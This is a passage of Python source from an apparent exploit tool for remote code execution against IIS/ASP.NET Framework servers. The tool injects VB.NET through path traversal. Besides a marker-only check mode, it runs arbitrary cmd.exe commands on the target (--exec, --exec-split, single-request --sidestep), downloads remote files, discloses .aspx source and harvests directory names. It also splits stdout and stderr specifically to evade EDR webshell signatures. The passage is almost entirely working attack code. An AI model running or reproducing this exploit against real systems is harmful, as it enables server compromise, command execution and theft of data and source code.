def send(host, port, tls, request, timeout, insecure, connect_timeout=None):
    if DRY_RUN:
        raise DryRunBlocked(host, port, request, via=PROXY)
    _stat_inc("requests_sent") # --stats: one wire request (retries count)
    if connect_timeout is None:
        connect_timeout = min(timeout, 8.0)
    sock = socket.create_connection(PROXY or (host, port), timeout=connect_timeout)
    try:
        if tls:
            if PROXY:                      # establish the tunnel before the handshake
                sock.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                              % (host, port, host, port)).encode("latin-1"))
                buf = b""
                while b"\r\n\r\n" not in buf:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    buf += chunk
                status = buf.split(b"\r\n", 1)[0]
                if b" 200" not in status:
                    raise OSError("proxy refused CONNECT: %s"
                                  % status.decode("latin-1", "replace")[:90])
            context = ssl.create_default_context()
            if insecure:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()


def send_retry(host, port, tls, request, timeout, insecure,
               retries=3, backoff=1.0, connect_timeout=None):
    """send() with retries: targets behind load balancers intermittently drop the
    TLS handshake or reset the connection. Raises the last OSError if all fail."""
    last = None
    for i in range(max(1, retries)):
        try:
            return send(host, port, tls, request, timeout, insecure, connect_timeout)
        except OSError as error:            # incl. ssl.SSLError and socket.timeout
            last = error
            if i + 1 < retries:
                time.sleep(backoff * (i + 1))
    raise last


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def response_body(response):
    head, _, body = response.partition(b"\r\n\r\n")
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    return head, body


def attempt(host, port, tls, request, timeout, insecure, verbose, retries=3, backoff=1.0,
            connect_timeout=None):
    """Send one request and report (found, status, head, body). status is the HTTP
    status line, "NO RESPONSE" when the connection closed with no bytes, or "ERR: ..."."""
    try:
        response = send_retry(host, port, tls, request, timeout, insecure,
                              retries, backoff, connect_timeout)
    except OSError as error:
        return False, "ERR: " + str(error), b"", b""
    head, body = response_body(response)
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    found = re.search(rb"NEMESIIS-RCE:[A-Za-z0-9][A-Za-z0-9._-]{2,63}", body) is not None
    return found, status, head, body


def report(status, head, body, verbose):
    """Human-readable result: headers (with --verbose), the status, the marker token,
    and the command output as plain text (no repr, real newlines)."""
    if verbose and head:
        print(head.decode("latin-1"))
    if not (verbose and head):
        print("status=" + status)
    text = body.decode("latin-1", "replace")
    match = re.search(r"NEMESIIS-RCE:[A-Za-z0-9][A-Za-z0-9._-]{2,63}", text)
    if match:
        print("marker=" + text[match.start():match.end()].rstrip(":"))
        output = (text[:match.start()] + text[match.end():])
    else:
        output = text
    output = output.strip("\r\n")
    if output:
        print("----- output -----")
        print(output)
        print("------------------")
    if match:
        print("result=VULNERABLE")
    else:
        print("result=NOT CONFIRMED (check --callback listener if used)")


def is_soft_fail(status):
    """True when a miss might be transient (host busy / LB flip) and re-trying the
    same name with a fresh nonce is worthwhile: 5xx, empty response, or transport error.
    A 4xx (wrong WinSxS name, or the segment/URL rejected) is a hard miss."""
    if not status or status == "NO RESPONSE" or status.startswith("ERR:"):
        return True
    parts = status.split()
    if len(parts) >= 2 and parts[1][:1] == "5":
        return True
    return False


def harvest(target, name, timeout=15.0, insecure=True, retries=3):
    """Once a host is confirmed, read the exact aspnet_webadmin directory names it
    carries (via the X-Cmd console path) so later runs need no guesswork.
    Best-effort: returns [] where the WScript.Shell COM path is blocked."""
    body = build_body(uuid.uuid4().hex[:8], cmd="x", header_cmd=True)
    path = path_universal(name, body)
    host, port, tls, request = build_request(target, path, ["X: " + HARVEST_CMD])
    try:
        response = send_retry(host, port, tls, request, timeout, insecure, retries)
    except OSError:
        return []
    _, bd = response_body(response)
    return sorted({m.group(0).decode("latin-1") for m in HARVEST_RE.finditer(bd)})


def download_once(target, name, remote, timeout, insecure, retries, backoff,
                  connect_timeout=None):
    """One --download attempt. Returns (data | None, status). Reads the remote file
    (header F) as base64 and returns the decoded bytes."""
    body = build_body_download(uuid.uuid4().hex[:8])
    path = path_universal(name, body)
    host, port, tls, request = build_request(target, path, ["F: " + remote])
    _found, status, _head, bd = attempt(host, port, tls, request, timeout, insecure,
                                        False, retries, backoff, connect_timeout)
    match = re.search(rb"NRS:([A-Za-z0-9+/=]+)", bd)
    if not match:
        return None, status
    b64 = match.group(1) + b"=" * (-len(match.group(1)) % 4)
    try:
        return base64.b64decode(b64, validate=False), status
    except Exception:
        return None, status


# --------------------------------------------------------------------------- #
# --check : non-weaponized verdict + response attribution #
# --------------------------------------------------------------------------- #
def check_verdict(status, found):
    """Map one marker-mode response to (verdict, note).

    Attribution is modelled on the public dinosn PoC's outcome table, reworded:
      400 rejected at http.sys / WAF (segment over budget / bad name / traversal
           blocked) -- the request never reached ASP.NET
      403 WAF / request-filtering block
      404 path or name not found (wrong WinSxS, patched, or not a VB-ASP.NET page)
      500 the page compiled but the injected code threw (often wrong file/host)
      NR no response / timeout -> load balancer or sandbox dropped the request
    """
    if found:
        return "VULNERABLE", "marker present: injected VB compiled and executed on the server"
    if status.startswith("ERR:"):
        return "NOT VULNERABLE", "transport error (" + status[4:60] + ") - LB/sandbox drop; retry"
    m = re.search(r"\b([1-5]\d{2})\b", status or "")
    code = int(m.group(1)) if m else None
    if code is None:
        return "NOT VULNERABLE", "NO RESPONSE/timeout - load-balancer or sandbox drop; retry"
    return "NOT VULNERABLE", {
        400: "400 rejected at http.sys/WAF (segment over budget / bad name / traversal blocked)",
        403: "403 WAF/request-filtering block",
        404: "404 path/name not found (wrong WinSxS, patched, or not VB-ASP.NET)",
        500: "500 compiled but threw (often wrong file/host); try another name",
        200: "200 with no marker: page served but injected VB did not run -- patched, not VB-ASP.NET, or compilation debug is enabled (with debug=\"true\" the generated source begins with #ExternalChecksum instead of #ExternalSource and the payload cannot compile, so the verdict would be vacuous either way)",
    }.get(code, "%d response with no marker" % code)


def _coerce_depth(piece):
    """One positive integer traversal depth ('...' count), or ValueError."""
    if isinstance(piece, bool):
        raise ValueError("--dots must be positive integer depths (got %r)" % (piece,))
    text = str(piece).strip()
    try:
        value = int(text, 10) if not isinstance(piece, int) else piece
    except (TypeError, ValueError):
        raise ValueError("--dots must be positive integer depths (got %r)" % (piece,)) from None
    if value < 1:
        raise ValueError("--dots must be positive integer depths (got %r)" % (piece,))
    return value


def parse_dots_values(raw=None):
    """Repeatable / comma-list '--dots' value -> ordered list of positive ints.

    Accepts None (-> [8]), int, '8,12,16', ['8,12','16'], [8,12,16]; repeated
    entries are kept, order preserved. Default is [8], i.e. behavior."""
    if raw is None:
        return [8]
    if raw == []:
        return [8]
    if isinstance(raw, int):
        return [_coerce_depth(raw)]
    items = [raw] if isinstance(raw, str) else list(raw)
    values = []
    for item in items:
        if isinstance(item, int):
            values.append(_coerce_depth(item))
            continue
        for piece in str(item).split(","):
            if piece.strip() == "":
                raise ValueError("--dots must be positive integer depths (got %r)" % (item,))
            values.append(_coerce_depth(piece.strip()))
    return values or [8]


def dots_values(args):
    """Traversal depths ('...' counts) requested for this run; default [8].

    staged profiles: --triage pins the run to depth 8 ONLY (escalation is
    an explicit operator re-run with --exhaustive / --dots); --exhaustive is
    exactly the old `--dots 8,12,16`. An explicit --dots always wins its own
    value and cannot be combined with the staged flags (parser-enforced)."""
    if getattr(args, "triage", False):
        return [8]
    if getattr(args, "exhaustive", False):
        return [8, 12, 16]
    return parse_dots_values(getattr(args, "dots", None))


def first_dots(args):
    """First requested depth, for single-probe modes (multi-depth: check/fleet)."""
    return dots_values(args)[0]


IN_SCOPE_NOTE = (
    "not proven patched; no carrier×depth produced a marker; "
    "could be a corpus miss/depth/webroot issue"
)


def _response_header(head, name):
    """Case-insensitive single header value from a raw HTTP response head."""
    if not head:
        return ""
    text = head.decode("latin-1", "replace") if isinstance(head, (bytes, bytearray)) else str(head)
    lines = text.replace("\r\n", "\n").split("\n")
    wanted = name.lower()
    for line in lines[1:]:
        key, sep, value = line.partition(":")
        if sep and key.strip().lower() == wanted:
            return value.strip()
    return ""


def response_in_scope(head):
    """True when a response fingerprints IIS / ASP.NET Framework.

    Scope signals (): Server, X-Powered-By, X-AspNet-Version.
    A marker hit is independently in-scope; this helper only reads headers."""
    server = _response_header(head, "Server").lower()
    powered_by = _response_header(head, "X-Powered-By").lower()
    aspnet_version = _response_header(head, "X-AspNet-Version").strip()
    if not server and not powered_by and not aspnet_version:
        return False
    return bool(
        "microsoft-iis" in server
        or re.search(r"\biis\b", server)
        or server.startswith("iis/")
        or "microsoft-iis" in powered_by
        or re.search(r"\biis\b", powered_by)
        or "asp.net" in server
        or "asp.net" in powered_by
        or aspnet_version
    )


def _cap(names, args):
    n = int(getattr(args, "max_names", 0) or 0)
    return names[:n] if n and names else names


def target_names(args, target=None):
    """WinSxS name list for a run: honours --simple/--file/--winsxs/--no-cache/--arch.

    ordering pipeline (winner-first cache behavior unchanged):
      explicit --winsxs -> operator's list verbatim (overrides ALL ordering)
      otherwise -> cached winner first (order_names)
                          -> drop names already hard-missed at every requested
                             depth for this (scheme, vhost) (negative cache)
                          -> CARRIER_PRIORITY first (base-rate ordering)
                          -> x86, amd64, arm64 staging (triage drops arm64)
                          -> explicit --arch override last (operator wins)
    --no-cache skips the negative-cache filter (nothing is read or written)."""
    target = target or args.target
    if args.simple or args.target_rel:
        names = [None]
    elif args.winsxs:
        return _cap(order_for_banner(order_by_arch(list(args.winsxs), args.arch),
                                      getattr(args, "banner_token", None)), args)
    elif args.no_cache:
        names = list(WINSXS_DIRS)
        names = order_by_priority(names)
        names = order_by_arch_stage(names, triage=bool(getattr(args, "triage", False)),
                                    arch=args.arch,
                                    all_arch=bool(getattr(args, "all_arch", False)))
        return _cap(order_for_banner(order_by_arch(names, args.arch),
                                      getattr(args, "banner_token", None)), args)
    else:
        names = order_names(target)
        miss_map = miss_map_for(target, getattr(args, "host_header", None))
        winner = profile_for(target).get("winsxs")
        if miss_map:
            depths = dots_values(args)
            names, skipped = filter_cached_misses(names, miss_map, depths, winner)
            _stat_inc("cached_miss_skipped", len(skipped))
        names = order_by_priority(names)
        names = order_by_arch_stage(names, triage=bool(getattr(args, "triage", False)),
                                    arch=args.arch, keep=winner,
                                    all_arch=bool(getattr(args, "all_arch", False)))
        if winner and winner in names:      # cache-first survives all re-ordering
            names = [winner] + [n for n in names if n != winner]
        return _cap(order_by_arch(names, args.arch), args)
    names = order_by_priority(names)
    names = order_by_arch_stage(names, triage=bool(getattr(args, "triage", False)),
                                arch=args.arch,
                                all_arch=bool(getattr(args, "all_arch", False)))
    return order_by_arch(names, args.arch)


def _rand_uniq(args):
    return "".join(random.choices(string.ascii_letters, k=args.uniq_len))


def universal_pad(args):
    """Effective length of the 's' pad segment in the universal path .
    --pad N sets it directly (0 = omit the segment); --pad-auto / --webroot-len N
    scale it from the physical webroot length instead of the fixed 42:

        pad = max(0, 42 - (webroot_len - 18))

    (Searchlight: the checked path is webroot + request path, so every extra
    webroot char consumes one char of the 260-char IsSuspiciousPhysicalPath
    budget and the pad -- the only free-length component -- shrinks 1:1; an
    18-char C:\\inetpub\\wwwroot needs the full 42, Exchange's ~74-char
    /owa/auth webroot needs none). Default: 42, the known-good earlier value,
    so the default request bytes are unchanged."""
    if getattr(args, "pad_auto", False):
        return max(0, DEFAULT_PAD - (int(args.webroot_len) - DEFAULT_WEBROOT_LEN))
    if getattr(args, "pad", None) is not None:
        return int(args.pad)
    return DEFAULT_PAD


def universal_kwargs(args):
    """(pad, split, seg_max) for path_universal from parsed CLI args .
    With defaults (no --pad/--pad-auto/--split/--split-chars) this returns
    (42, False, 240), which path_universal maps to the unchanged single-segment
    earlier request bytes."""
    split = bool(getattr(args, "split", False) or getattr(args, "split_chars", None))
    seg_max = int(getattr(args, "split_chars", None) or SPLIT_SEG_MAX)
    return universal_pad(args), split, seg_max


def run_check(args):
    """--check: send the harmless marker (never a command), print one attributed
    line, and return 0/1 (1 = VULNERABLE). --json adds a JSON object.

    sweep carriers × every requested traversal depth (--dots repeatable /
    comma-list; default [8]); stop at the first marker. Verdict is trichotomy:
      VULNERABLE marker produced
      IN_SCOPE IIS/ASP.NET fingerprint but no carrier×depth marker; NOT proven
                   patched (corpus miss / depth / webroot issue possible)
      NOT VULNERABLE no marker and no IIS/ASP.NET fingerprint (or other miss)
    Additive outputs: `in_scope` bool; winning `depth`; old fields unchanged.
    a non-marker verdict additionally carries corpus-coverage awareness
    -- the Server banner (or --iis-version) is mapped to the required netfx-
    2.0/3.5 carrier, the note gains a CORPUS-GAP sentence when that
    generation has no held carrier (the result is VACUOUS for the
    legacy-runtime lane), coverage=unknown when the generation cannot be
    known, and --json carries it as the `coverage` object."""
    names = target_names(args)
    depths = dots_values(args)
    attempts = 1 if args.nonce else max(1, args.attempts)
    host_header = getattr(args, "host_header", None)
    pad, split, seg_max = universal_kwargs(args) # delivery knobs
    miss_map = {} if args.no_cache else miss_map_for(args.target, host_header)
    triage_winner = profile_for(args.target).get("winsxs")
    result = None
    scope_seen = False
    server_seen = "" # Server banner for the coverage note
    done = False
    shape_checked = False   # one benign probe settles 400=shape vs 400=name
    shape_rejected = False
    for name in names:
        # negative cache: a name whose every requested depth is already a
        # recorded hard miss for this (scheme, vhost) is never re-probed.
        if (name and name != triage_winner and depths
                and set(depths) <= missed_depths(miss_map, name)):
            _stat_inc("cached_miss_skipped")
            continue
        hard_depths, last_status, probed = set(), None, False
        for dots in depths:
            if done:
                break
            if dots in missed_depths(miss_map, name):
                _stat_inc("cached_depth_skipped")
                continue
            for _ in range(attempts):
                nonce = args.nonce or uuid.uuid4().hex[:8]
                body = build_body(nonce, tag=args.tag)
                path = (path_simple(args.page, body, pad=args.pad) if args.simple
                        else path_universal(name, body, _rand_uniq(args),
                                            target_rel=args.target_rel, base_path=args.base_path,
                                            dots=dots, pad=pad, split=split, seg_max=seg_max))
                host, port, tls, request = build_request(args.target, path, None, args.host_header)
                found, status, head, body_bytes = attempt(
                    host, port, tls, request, args.timeout, args.insecure, args.verbose,
                    args.retries, args.backoff, args.connect_timeout)
                if not probed:
                    probed = True
                    _stat_inc("carriers_tried")
                scope_seen = scope_seen or response_in_scope(head)
                if not server_seen:
                    server_seen = _response_header(head, "Server")
                verdict, note = check_verdict(status, found)
                marker = None
                if found:
                    mm = re.search(rb"NEMESIIS-RCE:[^\s<>&\"']*", body_bytes)
                    marker = mm.group(0).decode("latin-1") if mm else "NEMESIIS-RCE"
                result = {"target": args.target, "status": status, "verdict": verdict,
                          "winsxs": name, "found": found, "marker": marker, "note": note,
                          "carrier_note": CARRIER_NOTE, "in_scope": bool(found or scope_seen),
                          "depth": None}
                if found:
                    result["verdict"] = "VULNERABLE"
                    result["note"] = check_verdict(status, True)[1]
                    result["in_scope"] = True
                    result["depth"] = dots
                    done = True
                    break
                # Keep scanning remaining carriers×depths; a hard miss on one
                # carrier is not evidence that the host is out of scope. Retry
                # this cell with a fresh nonce only when the miss looks transient.
                if not is_soft_fail(status):
                    break
                if args.delay:
                    time.sleep(args.delay)
            if not done and status is not None and miss_status(status):
                hard_depths.add(dots)
                last_status = status
            if args.delay and not done:
                time.sleep(args.delay)
        # A 400 could be "wrong name" or "this host refuses the shape". One benign
        # same-length request measures which -- at 8-space indent, so the break exits the
        # CARRIER loop. Inside the depth loop it exited only that loop, and every carrier
        # was then cached as a 400@8 miss, guaranteeing future false negatives.
        if (not done and not shape_checked and status and " 400 " in str(status)
                and str(status).startswith("HTTP/")):
            shape_checked = True
            if " 400 " in shape_control(args.target, path, args):
                shape_rejected = True
        if shape_rejected:
            break
        if done:
            break
        if not args.no_cache and name and hard_depths and not shape_rejected:
            record_miss(args.target, name, last_status, hard_depths, host_header)

    if result is None:                     # defensive; target_names is non-empty
        v, n = check_verdict("NO RESPONSE", False)
        result = {"target": args.target, "status": "NO RESPONSE", "verdict": v,
                  "winsxs": names[0] if names else None, "found": False, "marker": None,
                  "note": n, "carrier_note": CARRIER_NOTE, "in_scope": scope_seen,
                  "depth": None}

    in_scope = bool(result["found"] or scope_seen)
    if shape_rejected and not result["found"]:
        # Measured, not guessed: a same-length benign request was refused the same
        # way, so the SHAPE is the problem -- URL/segment limit or request filtering.
        # Saying "not vulnerable" here would be a lie; saying "in scope" wastes the
        # reader's time. This host was not tested.
        result["status"] = "PATH-REJECTED"
        verdict = "NOT TESTED"
        note = ("host refuses the request shape (URL/segment limit or request "
                "filtering), measured with a same-length benign request -- the host "
                "was NOT tested")
        in_scope = False
        depth = None
    elif result["found"]:
        verdict = "VULNERABLE"
        note = check_verdict(result["status"], True)[1]
        depth = result.get("depth")
    elif in_scope:
        verdict = "IN_SCOPE"
        note = IN_SCOPE_NOTE
        depth = None
    else:
        verdict = result["verdict"]
        note = result["note"]
        depth = None
    result["verdict"] = verdict
    result["note"] = note
    result["in_scope"] = in_scope
    result["depth"] = depth
    if not result["found"] and STATS.get("carriers_tried", 0) == 0 \
            and STATS.get("cached_miss_skipped", 0) > 0:
        # Every carrier of this run was served by the negative cache: say so,
        # or the bare "NO RESPONSE" line would read like a transport failure.
        escalate = (" [all %d carriers are cached hard misses at depth(s) %s -- "
                    "escalate with --exhaustive/--dots or --no-cache to re-probe]"
                    % (STATS["cached_miss_skipped"],
                       ",".join(str(d) for d in depths)))
        note += escalate
        result["note"] = note

    # corpus coverage: a non-marker verdict must distinguish
    # tested-and-negative from could-not-have-found-it. Read the Server banner
    # (or an explicit --iis-version), map the generation to its required
    # netfx- 2.0/3.5 carrier and annotate when no carrier for that generation
    # is held. Never guessed: no banner and no override -> coverage=unknown.
    banner_token = iis_from_server(server_seen)
    override_token = iis_from_server(getattr(args, "iis_version", None) or "")
    token = override_token or banner_token
    if not result["found"] and (in_scope or override_token):
        coverage = coverage_for_iis(token) if token else None
        if coverage is None:
            if token:
                note += (" coverage=unknown (IIS/%s has no netfx- generation "
                         "mapping; the OS is not guessed from anything else)"
                         % token)
            else:
                note += (" coverage=unknown (no Server banner and no --iis-version; "
                         "the target's Windows build cannot be known without "
                         "guessing)")
            result["coverage"] = {"iis": token or None, "state": "unknown"}
        else:
            result["coverage"] = {"iis": coverage["iis"], "os": coverage["os"],
                                  "netfx_build": coverage["netfx_build"],
                                  "held": coverage["held"],
                                  "held_versions": coverage["held_versions"]}
            if not coverage["held"]:
                note += " " + coverage["gap_note"]
        result["note"] = note

    marker_part = (" marker=" + result["marker"]) if result["marker"] else ""
    depth_part = (" depth=%d" % depth) if depth is not None else ""
    in_scope_part = " in_scope=%s" % ("true" if in_scope else "false")
    print("CHECK target=%s status=%s verdict=%s winsxs=%s%s%s%s note=%s"
          % (result["target"], result["status"], verdict, result["winsxs"],
             marker_part, depth_part, in_scope_part, note))
    if args.verbose:
        print("carrier " + CARRIER_NOTE)
        print("in_scope=%s" % ("true" if in_scope else "false"))
        if depth is not None:
            print("depth=%d" % depth)
        print("depths_tried=%s" % ",".join(str(d) for d in depths))
    if getattr(args, "stats", False):
        result["stats"] = stats_dict(args, result["winsxs"] if result["found"] else None)
        print_stats(args, result["winsxs"] if result["found"] else None)
    if args.json:
        print(json.dumps(result))
    return 1 if result["found"] else 0


# --------------------------------------------------------------------------- #
# --disclose : READ-ONLY source-code disclosure (Searchlight second-order #1) #
# --------------------------------------------------------------------------- #
def path_disclose(remote):
    """The exact request shape from the Searchlight writeup (verbatim), generalised
    to an arbitrary webroot-relative PATH:

        GET /(X(A))/<PATH>.js/ssssss/..?\\..\\\\\\?q=1

    A cookieless token (Gadget B) + the stale-savedQuery bug puts `?\\..\\\\\\` into
    the path info; ASP.NET then trims `pathTranslated` by the Path/FilePath length
    delta (8) even though IIS already stripped the trailing backslashes, so the
    physical path loses `.js?\\..` and points at the real .aspx, which the *.js
    StaticFileHandler then serves as text. No URL-encoding is applied: the writeup
    sends the backslashes literally, and the raw socket transport preserves them."""
    return "/(X(A))/" + remote.lstrip("/") + ".js/ssssss/..?\\..\\\\\\?q=1"


def disclose_verdict(status, body):
    """(verdict, note) for one --disclose response, attributed like --check."""
    if status.startswith("ERR:"):
        return "NOT DISCLOSED", "transport error (" + status[4:60] + ")"
    m = re.search(r"\b([1-5]\d{2})\b", status or "")
    code = int(m.group(1)) if m else None
    if code is None:
        return "NOT DISCLOSED", "NO RESPONSE/timeout - sandbox/LB drop; retry"
    text = body.decode("latin-1", "replace") if body else ""
    looks_src = ("<%" in text or "using System" in text or "namespace " in text
                 or "Page Language" in text or "Inherits=" in text)
    if code == 200 and looks_src:
        return "SOURCE DISCLOSED", "200 with ASP.NET source markers in the body"
    if code == 200 and not text.strip():
        return "NOT DISCLOSED", "200 but empty body (handler served nothing)"
    if code == 200:
        return "NOT DISCLOSED", "200 but body has no ASP.NET source markers (static 200/redirect page)"
    return "NOT DISCLOSED", {
        400: "400 rejected at http.sys/WAF (bad name / traversal blocked)",
        403: "403 WAF/request-filtering block",
        404: "404 physical path not found (no such file, no *.js handler, or patched)",
        500: "500 compiled but threw",
    }.get(code, "%d response with no source" % code)


def run_disclose(args):
    """--disclose PATH: send the (read-only GET) source-disclosure request and print
    the returned source, bounded to --disclose-bytes. Returns 1 when source markers
    are present in a 200 body. --json adds a JSON object (source truncated)."""
    path = path_disclose(args.disclose)
    host, port, tls, request = build_request(args.target, path, None, args.host_header)
    found, status, head, body_bytes = attempt(
        host, port, tls, request, args.timeout, args.insecure, args.verbose,
        args.retries, args.backoff, args.connect_timeout)
    verdict, note = disclose_verdict(status, body_bytes)
    limit = max(0, args.disclose_bytes)
    shown = body_bytes[:limit]
    print("DISCLOSE target=%s path=%s status=%s verdict=%s bytes=%d note=%s"
          % (args.target, path, status, verdict, len(body_bytes), note))
    if shown:
        print("----- source (first %d of %d bytes) -----" % (len(shown), len(body_bytes)))
        sys.stdout.write(shown.decode("latin-1", "replace"))
        print("\n------------------")
    if args.json:
        print(json.dumps({
            "target": args.target, "path": path, "status": status, "verdict": verdict,
            "bytes": len(body_bytes), "note": note,
            "source": shown.decode("latin-1", "replace")}))
    return 1 if verdict == "SOURCE DISCLOSED" else 0


# --------------------------------------------------------------------------- #
# --exec / --exec-split : two-request stable command execution #
# --------------------------------------------------------------------------- #
def _spawn_exec(args, name, spawn_args):
    """Request 1: spawn `cmd.exe` with `spawn_args` (the full argument string,
    including any redirection) via the injected Diagnostics.Process.Start. The
    exe/args normally ride in the X/Y headers; with --query-cmd only the argument
    string is carried, in the query (Request("q")), and the exe is fixed cmd.exe.
    A dropped / no-response spawn is normal (the process still runs), so the status
    line is returned for logging only."""
    nonce = uuid.uuid4().hex[:8]
    pad, split, seg_max = universal_kwargs(args) # delivery knobs
    if args.query_cmd:
        body = _body_query_proc(nonce)
        path = path_universal(name, body, _rand_uniq(args), target_rel=args.target_rel,
                              base_path=args.base_path, dots=first_dots(args),
                              pad=pad, split=split, seg_max=seg_max) \
            + _query_redirect(spawn_args)
        extra = None
    else:
        body = build_body(nonce, cmd=spawn_args, proc=True)
        path = path_universal(name, body, _rand_uniq(args), target_rel=args.target_rel,
                              base_path=args.base_path, dots=first_dots(args),
                              pad=pad, split=split, seg_max=seg_max)
        extra = ["X: cmd.exe", "Y: " + spawn_args]
    host, port, tls, req = build_request(args.target, path, extra, args.host_header)
    try:
        r = send_retry(host, port, tls, req, args.timeout, args.insecure, retries=1,
                       backoff=args.backoff, connect_timeout=args.connect_timeout)
        line = r.split(b"\r\n", 1)[0]
        return line.decode("latin-1") if line else "NO RESPONSE"
    except OSError as error:
        return "ERR: " + str(error)


def _read_file(args, name, remote):
    """Request 2: read `remote` back in-band (header F) through the --read path.
    Returns (status, text) where text is None when the marker was absent."""
    nonce = uuid.uuid4().hex[:8]
    body = build_body_read(nonce)
    pad, split, seg_max = universal_kwargs(args) # delivery knobs
    path = path_universal(name, body, _rand_uniq(args), target_rel=args.target_rel,
                          base_path=args.base_path, dots=first_dots(args),
                          pad=pad, split=split, seg_max=seg_max)
    host, port, tls, req = build_request(args.target, path, ["F: " + remote], args.host_header)
    found, status, head, body_bytes = attempt(host, port, tls, req, args.timeout, args.insecure,
                                              args.verbose, args.retries, args.backoff,
                                              args.connect_timeout)
    if not found:
        return status, None
    text = body_bytes.decode("latin-1", "replace")
    mm = re.search(r"NEMESIIS-RCE:[A-Za-z0-9][A-Za-z0-9._-]{2,63}", text)
    output = (text[:mm.start()] + text[mm.end():]) if mm else text
    return status, output.strip("\r\n")


def run_exec(args):
    """--exec: request 1 spawns `cmd.exe /c CMD > <tmp> 2>&1` via
    Diagnostics.Process.Start (exe/args in the X and Y headers); a dropped or
    missing spawn response is tolerated because the process still runs. Then
    request 2 reads <tmp> back through the --read path and prints the output.
    Returns 1 when the read-back carried the marker (output present)."""
    outfile = args.exec_out
    # As with --patch-check: wrap only if there is an '&' chain, or the command's
    # own parentheses get read as cmd grouping.
    spawn_args = "/c " + (("(" + args.exec_cmd + ")") if "&" in args.exec_cmd
                             else args.exec_cmd) + " > " + outfile + " 2>&1"
    for name in target_names(args):
        print("EXEC target=%s winsxs=%s cmd=%s tmp=%s" % (args.target, name, args.exec_cmd, outfile))
        spawn = _spawn_exec(args, name, spawn_args)
        print("spawn status=" + spawn + "  (dropped is expected; the process still runs)")
        if args.delay:
            time.sleep(args.delay)
        time.sleep(max(0.0, args.exec_sleep))
        status, output = _read_file(args, name, outfile)
        print("read  status=" + status)
        if output is not None:
            if output:
                print("----- output -----")
                print(output)
                print("------------------")
            print("result=VULNERABLE")
            return 1
        # A hard 4xx means the name/path is wrong; advance to the next name.
        if not is_soft_fail(status):
            print("result=NOT CONFIRMED (name/path not found)")
        if args.delay:
            time.sleep(args.delay)
    return 0


def run_exec_split(args):
    """--exec-split: like --exec, but the spawned command writes stdout and stderr
    to two distinct files (default <--exec-split-out>o.txt / e.txt) instead of a
    single `> f 2>&1`. Both files are read back and printed separately. Rationale
    (CN intel): a `2>&1` redirect is a recognisable EDR webshell signature.
    Returns 1 when either read-back carried the marker."""
    out_o = args.exec_split_out + "o.txt"
    out_e = args.exec_split_out + "e.txt"
    # The parens are load-bearing. Without them cmd binds the redirect to the LAST
    # command in an "a & b & c" chain and the earlier commands' output goes nowhere,
    # so a multi-command --exec-split returns a plausible-looking but incomplete
    # result. This differed from _harvest_exec, which had always wrapped correctly.
    spawn_args = "/c (" + args.exec_split_cmd + ") > " + out_o + " 2> " + out_e
    for name in target_names(args):
        print("EXEC-SPLIT target=%s winsxs=%s cmd=%s stdout=%s stderr=%s"
              % (args.target, name, args.exec_split_cmd, out_o, out_e))
        spawn = _spawn_exec(args, name, spawn_args)
        print("spawn status=" + spawn + "  (dropped is expected; the process still runs)")
        if args.delay:
            time.sleep(args.delay)
        time.sleep(max(0.0, args.exec_sleep))
        status_o, out = _read_file(args, name, out_o)
        print("stdout status=" + status_o)
        if out:
            print("----- stdout -----")
            print(out)
            print("------------------")
        if args.delay:
            time.sleep(args.delay)
        time.sleep(max(0.0, args.exec_sleep))
        status_e, err = _read_file(args, name, out_e)
        print("stderr status=" + status_e)
        if err is not None:
            if err:
                print("----- stderr -----")
                print(err)
                print("------------------")
        if out is not None or err is not None:
            print("result=VULNERABLE")
            return 1
        if not (is_soft_fail(status_o) or is_soft_fail(status_e)):
            print("result=NOT CONFIRMED (name/path not found)")
        if args.delay:
            time.sleep(args.delay)
    return 0


def run_exec_sidestep(args, split=False):
    """--sidestep (alias --maxlen-bypass): SINGLE-REQUEST in-band execution.

    Instead of the two-request --exec flow (spawn, wait, read the temp file back),
    one request injects a compact Shell(...,Wait=True) body that runs
    `cmd /c <cmd> > %TEMP%\\o` and reflects the output in the same response. The
    command is embedded in the request path, so it must avoid _SIDESTEP_UNSAFE; an
    unsafe command transparently falls back to the two-request path.

    NB: this achieves the *goal* (no two-request split) by keeping the
    injected VB under the http.sys UrlSegmentMaxLength budget. The Searchlight
    `maxUrlLength` sidestep (/x:y/probe.ashx/?\\..\\..\\..) was tested live and does
    NOT lift that kernel limit (400 Microsoft-HTTPAPI/2.0); see the report evidence.
    Returns 1 when the response carried command output."""
    cmd = args.exec_split_cmd if split else args.exec_cmd
    try:
        body = build_body_sidestep(uuid.uuid4().hex[:8], cmd)
    except ValueError as bad:
        print("note: --sidestep falling back to the two-request path (%s)" % bad)
        return run_exec_split(args) if split else run_exec(args)
    label = "SIDESTEP-SPLIT" if split else "SIDESTEP"
    pad, split_kw, seg_max = universal_kwargs(args) # delivery knobs
    for name in target_names(args):
        nonce = args.nonce or uuid.uuid4().hex[:8]
        body = build_body_sidestep(nonce, cmd)
        path = path_universal(name, body, _rand_uniq(args), target_rel=args.target_rel,
                              base_path=args.base_path, dots=first_dots(args),
                              pad=pad, split=split_kw, seg_max=seg_max)
        if args.dry_run:
            if args.decode:
                import urllib.parse as up
                print("--- injected VB.NET (U+2028 -> newline) ---")
                print("\n".join(up.unquote(s) for s in body))
            print("GET " + path)
            _, _, _, request = build_request(args.target, path, None, args.host_header)
            print("request_sha256=" + hashlib.sha256(request).hexdigest())
            print("sidestep_seg_len=%d" % seg_len_body(body))
            return 0
        host, port, tls, request = build_request(args.target, path, None, args.host_header)
        print("%s target=%s winsxs=%s cmd=%s tmp=%%TEMP%%\\o seg=%d request=1/1"
              % (label, args.target, name, cmd, seg_len_body(body)))
        try:
            r = send_retry(host, port, tls, request, args.timeout, args.insecure,
